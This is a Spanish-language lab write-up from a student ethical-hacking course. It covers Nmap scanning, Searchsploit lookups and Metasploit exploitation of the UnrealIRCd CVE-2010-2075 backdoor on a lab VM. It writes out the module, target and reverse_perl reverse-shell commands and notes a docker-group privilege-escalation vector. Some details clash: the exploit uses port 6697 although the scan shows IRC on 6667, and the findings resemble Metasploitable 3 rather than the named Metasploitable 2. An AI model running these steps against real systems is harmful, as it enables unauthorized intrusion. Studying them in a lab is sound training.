# practica-4-nmap-metasploit

![CVE](https://img.shields.io/badge/CVE-2010--2075-red)
![Severidad](https://img.shields.io/badge/severidad-cr%C3%ADtica-red)
![Explotación](https://img.shields.io/badge/explotaci%C3%B3n-exitosa-brightgreen)
![Shell](https://img.shields.io/badge/shell-obtenida-blue)
![Materia](https://img.shields.io/badge/materia-Hacker%20%C3%89tico%20I-lightgrey)
![Herramientas](https://img.shields.io/badge/herramientas-nmap%20%7C%20metasploit%20%7C%20searchsploit-informational)

`#pentesting` `#nmap` `#metasploit` `#unrealircd` `#kali-linux` `#metasploitable2` `#ethical-hacking`

Laboratorio de hacking ético: enumeración con **Nmap** y explotación de la vulnerabilidad **CVE-2010-2075** en UnrealIRCd 3.2.8.1 sobre una máquina **Metasploitable 2**, usando el framework **Metasploit**.

> 💡 Este repositorio también incluye `index.html`, una versión navegable de este mismo informe (estilo "página de repositorio"), lista para publicarse con GitHub Pages. Ver [instrucciones](#publicar-la-página-con-github-pages) al final.

## Índice

- [Introducción](#introducción)
- [Configuración del entorno](#configuración-del-entorno)
- [Metodología](#metodología)
- [Herramientas utilizadas](#herramientas-utilizadas)
- [Resultados del escaneo](#resultados-del-escaneo)
- [Servicios identificados y nivel de riesgo](#servicios-identificados-y-nivel-de-riesgo)
- [Búsqueda de exploits con Searchsploit](#búsqueda-de-exploits-con-searchsploit)
- [Explotación](#explotación)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Conclusión](#conclusión)
- [Recomendaciones](#recomendaciones)
- [Autora](#autora)

## Introducción

En el ámbito de la ciberseguridad, comprender cómo un atacante identifica y explota vulnerabilidades es fundamental para diseñar sistemas más seguros. Esta práctica aplica conocimientos de hacking ético en un entorno controlado, con dos máquinas virtuales: una atacante (**Kali Linux**) y una víctima intencionalmente vulnerable (**Metasploitable 2**).

El ejercicio recorre reconocimiento de red, escaneo de puertos y servicios, análisis de vulnerabilidades y explotación de al menos una de ellas, con herramientas usadas en pruebas de penetración profesionales: `nmap`, `searchsploit` y el framework `Metasploit`. El propósito es documentar todo el proceso replicando la metodología de un pentest real.

| Materia | Carrera | Docente | Fecha |
|---|---|---|---|
| Hacker Ético I | Seguridad Informática | Nelson | 10/07/2026 |

## Configuración del entorno

Red host-only entre dos máquinas virtuales. Se identificó la IP de cada host y se verificó la conectividad con `ping` en ambos sentidos antes de escanear.

| Rol | Sistema | Dirección IP | Interfaz |
|---|---|---|---|
| Atacante | Kali Linux | `10.6.97.130` | `eth1` |
| Víctima | Metasploitable 2 / Ubuntu | `10.6.97.129` | `eth1` |

<table>
<tr>
<td><img src="images/01-ip-kali.png" alt="IP de Kali Linux"><br><sub>Kali Linux — 10.6.97.130/24</sub></td>
<td><img src="images/02-ip-victim.png" alt="IP de Metasploitable"><br><sub>Metasploitable 2 — 10.6.97.129/24</sub></td>
</tr>
<tr>
<td><img src="images/03-ping-kali-to-victim.png" alt="Ping de Kali hacia la víctima"><br><sub>Kali → víctima: 0% packet loss</sub></td>
<td><img src="images/04-ping-victim-to-kali.png" alt="Ping de la víctima hacia Kali"><br><sub>Víctima → Kali: 0% packet loss</sub></td>
</tr>
</table>

> **Resultado:** ambos hosts respondieron correctamente, confirmando comunicación bidireccional antes de escanear.

## Metodología

Se siguió una metodología estructurada basada en las fases clásicas del pentesting, adaptadas al entorno de laboratorio:

1. **Configuración del entorno** — red host-only, identificación de IPs, verificación de conectividad.
2. **Enumeración y escaneo** — identificar puertos, servicios y versiones con Nmap.
3. **Análisis de vulnerabilidades** — investigar si los servicios encontrados tienen vulnerabilidades conocidas, con Searchsploit y scripts NSE.
4. **Explotación** — validar una vulnerabilidad y obtener acceso autorizado (shell, archivos o credenciales de prueba).
5. **Resultados** — documentar puertos, servicios, vulnerabilidades, la vulnerabilidad explotada, evidencias y el acceso obtenido.

## Herramientas utilizadas

| Herramienta | Función |
|---|---|
| **Kali Linux** | Sistema operativo para realizar las pruebas de seguridad. |
| **Metasploitable 2** | Máquina virtual vulnerable utilizada como objetivo. |
| **Nmap** | Descubrimiento de hosts, escaneo de puertos, detección de servicios y scripts NSE. |
| **Searchsploit** | Búsqueda local de vulnerabilidades y exploits conocidos a partir de las versiones detectadas. |
| **Ping** | Verificación de conectividad entre Kali y Metasploitable. |
| **VirtualBox / VMware** | Plataforma de virtualización para la red host-only / internal. |

## Resultados del escaneo

Se empleó Nmap para identificar los puertos abiertos, los servicios en ejecución y las versiones instaladas, determinando la superficie de ataque de la máquina objetivo.

### Escaneo inicial de puertos

```bash
nmap 10.6.97.129
```

![nmap básico](images/05-nmap-basic.png)

Se detectaron múltiples puertos abiertos correspondientes a FTP, SSH, HTTP, SMB e IRC, base para el análisis posterior.

### Detección de versiones y scripts NSE

```bash
nmap -sV -sC 10.6.97.129
```

![nmap -sV -sC](images/06-nmap-sv-sc.png)

`-sV` identificó las versiones de los servicios y `-sC` ejecutó scripts NSE básicos sobre la configuración del sistema (incluye `smb-os-discovery`: Samba 4.3.11-Ubuntu, cuenta usada: `guest`).

<details>
<summary><strong>Ver escaneo completo a todos los puertos — <code>nmap -sV -p- 10.6.97.129</code></summary>

![nmap -sV -p-](images/07-nmap-allports.jpg)

El barrido completo confirma las versiones y añade detalle de archivos expuestos vía HTTP (`chat/`, `drupal/`, `payroll_app.php`, `phpmyadmin/`) y un método `PUT` potencialmente riesgoso.

</details>

## Servicios identificados y nivel de riesgo

| Servicio | Versión | Puerto(s) | Descripción | Riesgo |
|---|---|---|---|---|
| FTP (ProFTPD) | 1.3.5 | 21/TCP | Transferencia de archivos entre sistemas. | 🟠 Alto |
| SSH (OpenSSH) | 6.6.1 | 22/TCP | Acceso remoto seguro mediante autenticación cifrada. | 🟡 Medio |
| Apache HTTP Server | 2.4.7 | 80/TCP | Servidor web que aloja aplicaciones y sitios. | 🟡 Medio |
| Samba (SMB) | 4.3.11 | 139, 445/TCP | Comparte archivos e impresoras entre Windows y Linux. | 🟠 Alto |
| **IRC (UnrealIRCd)** | **3.2.8.1\*** | **6667/TCP** | Servidor de chat IRC con backdoor conocido (CVE-2010-2075). | 🔴 **Crítico** |
| CUPS | 1.7 | 631/TCP | Sistema de impresión para Linux/Unix. | 🟢 Bajo |
| MySQL | detectada | 3306/TCP | Gestor de bases de datos relacional. | 🟡 Medio |
| Jetty | detectado | 8080/TCP | Servidor web basado en Java para aplicaciones. | 🟡 Medio |

**Composición por riesgo:** 🔴 Crítico · 1 — 🟠 Alto · 2 — 🟡 Medio · 4 — 🟢 Bajo · 1

## Búsqueda de exploits con Searchsploit

Searchsploit permitió identificar exploits públicos asociados a las versiones detectadas, facilitando la selección del módulo adecuado dentro de Metasploit.

<table>
<tr>
<td><img src="images/08-searchsploit-ftp.png" alt="searchsploit ProFTPD"><br><sub>FTP — <code>mod_copy</code> command execution (Metasploit)</sub></td>
<td><img src="images/09-searchsploit-ssh.png" alt="searchsploit OpenSSH"><br><sub>SSH — enumeración de usuarios, sin shellcodes</sub></td>
</tr>
<tr>
<td><img src="images/10-searchsploit-smb.png" alt="searchsploit Samba"><br><sub>SMB — <code>is_known_pipename</code> module load (Metasploit)</sub></td>
<td><img src="images/11-searchsploit-irc.png" alt="searchsploit UnrealIRCd"><br><sub>IRC — Backdoor Command Execution ← seleccionado</sub></td>
</tr>
</table>

> 🔴 **Servicio elegido: IRC (UnrealIRCd 3.2.8.1).** La versión distribuida oficialmente del proyecto contenía un backdoor insertado en el código fuente, documentado como **CVE-2010-2075**, con un exploit de rango `excellent` disponible en Metasploit.

## Explotación

Objetivo: validar la vulnerabilidad y obtener acceso autorizado al sistema de laboratorio mediante el módulo `exploit/unix/irc/unreal_ircd_3281_backdoor`.

**1. Iniciar Metasploit Framework**
Se inició con `msfconsole` (v6.4.135-dev, 2 654 exploits · 1 338 auxiliary · 2 141 payloads).

![msfconsole](images/12-msfconsole-banner.png)

**2. Buscar el módulo de la vulnerabilidad**
Con `search unrealircd` aparece `exploit/unix/irc/unreal_ircd_3281_backdoor` (2010-06-12, rank *excellent*, check: sí).

![search unrealircd](images/13-search-unrealircd.png)

**3. Configurar RHOSTS y RPORT**

```bash
use 0
set RHOSTS 10.6.97.129
set RPORT 6697
```

![set rhosts/rport](images/14-set-rhosts-rport.png)

**4. Elegir payload**

```bash
set PAYLOAD cmd/unix/reverse_perl
```

![set payload](images/15-set-payload.png)

**5. Configurar LHOST / LPORT y ejecutar**

```bash
set LHOST 10.6.97.130
set LPORT 4444
run
```

![set lhost/lport y run](images/16-set-lhost-lport-run.png)

**6. Shell obtenida**
El target resultó vulnerable; tras registrar un usuario IRC temporal se envió el comando de backdoor y se abrió la sesión de comandos. `whoami` confirma el acceso como `boba_fett`.

![shell obtenida](images/17-exploit-success-whoami.png)

## Escalada de privilegios

Con la shell obtenida se evaluó la posibilidad de escalar privilegios: el usuario `boba_fett` (uid=1121) pertenece al grupo `docker`, un vector de escalada conocido, y se listó un contenedor activo (`7_of_diamonds`).

![intento de escalada de privilegios](images/18-privesc-docker.png)

> ⚠️ **Impacto:** la explotación exitosa permitiría a un atacante ejecutar comandos de forma remota sobre el sistema comprometido, afectando confidencialidad, integridad y disponibilidad. En un entorno real esto representa un riesgo crítico que requiere mitigación inmediata.

## Conclusión

La práctica permitió comprobar cómo un entorno intencionalmente vulnerable, como Metasploitable 2, sirve para identificar y analizar debilidades de seguridad comunes en sistemas reales. El escaneo con Nmap identificó múltiples servicios expuestos, entre ellos un servidor IRC (UnrealIRCd 3.2.8.1) con una vulnerabilidad conocida y documentada (CVE-2010-2075) derivada de un backdoor insertado en el código fuente distribuido oficialmente por el proyecto.

Se utilizó Metasploit para explotar dicha vulnerabilidad mediante `exploit/unix/irc/unreal_ircd_3281_backdoor`, configurando RHOSTS, LHOST, LPORT y PAYLOAD. El ejercicio permitió comprender el flujo completo de un ataque: reconocimiento, escaneo, análisis de vulnerabilidades, explotación y obtención de acceso.

Se evidenció además que una explotación exitosa no depende únicamente de identificar el servicio correcto, sino también de la correcta selección del payload, la disponibilidad de herramientas en el sistema objetivo (telnet, perl, bash) y la configuración de red entre atacante y víctima — reforzando que no todos los intentos de explotación son exitosos al primer intento.

## Recomendaciones

- [x] Actualizar o eliminar servicios vulnerables como UnrealIRCd 3.2.8.1, que contiene un backdoor conocido públicamente.
- [x] Deshabilitar servicios innecesarios y aplicar el principio de mínima superficie de ataque.
- [x] Realizar auditorías periódicas con herramientas como nmap y searchsploit.
- [x] Si un exploit no genera sesión, probar payloads alternativos y verificar la conectividad de red antes de descartarlo.
- [x] Documentar cada paso del proceso para facilitar el informe y futuras auditorías.
- [x] Mantener actualizado el sistema operativo y aplicar periódicamente los parches de seguridad de los fabricantes.
- [x] Implementar un proceso continuo de monitoreo y gestión de vulnerabilidades para corregir debilidades antes de que sean explotadas.

## Autora

**Emely Carolina Carrasco Torres** — Matrícula 2025-0697
Carrera: Seguridad Informática · Materia: Hacker Ético I · Docente: Nelson
📺 [Video de la práctica](https://www.youtube.com/watch?v=Ym3l7d-MC4s)

---

### Publicar la página con GitHub Pages

Este repositorio incluye un `index.html` con el mismo contenido en formato de página visual (pestañas README/Commits/Archivos). Para publicarlo:

1. Entra al repositorio en GitHub → **Settings → Pages**.
2. En **Branch**, elige `main` y la carpeta `/ (root)` → **Save**.
3. En un par de minutos la página quedará disponible en `https://<tu-usuario>.github.io/practica-4-nmap-metasploit/`.

---

<sub>Construido con Kali Linux + Metasploitable 2 con fines educativos, en un entorno de laboratorio aislado — Instituto Tecnológico de las Américas (ITLA).</sub>
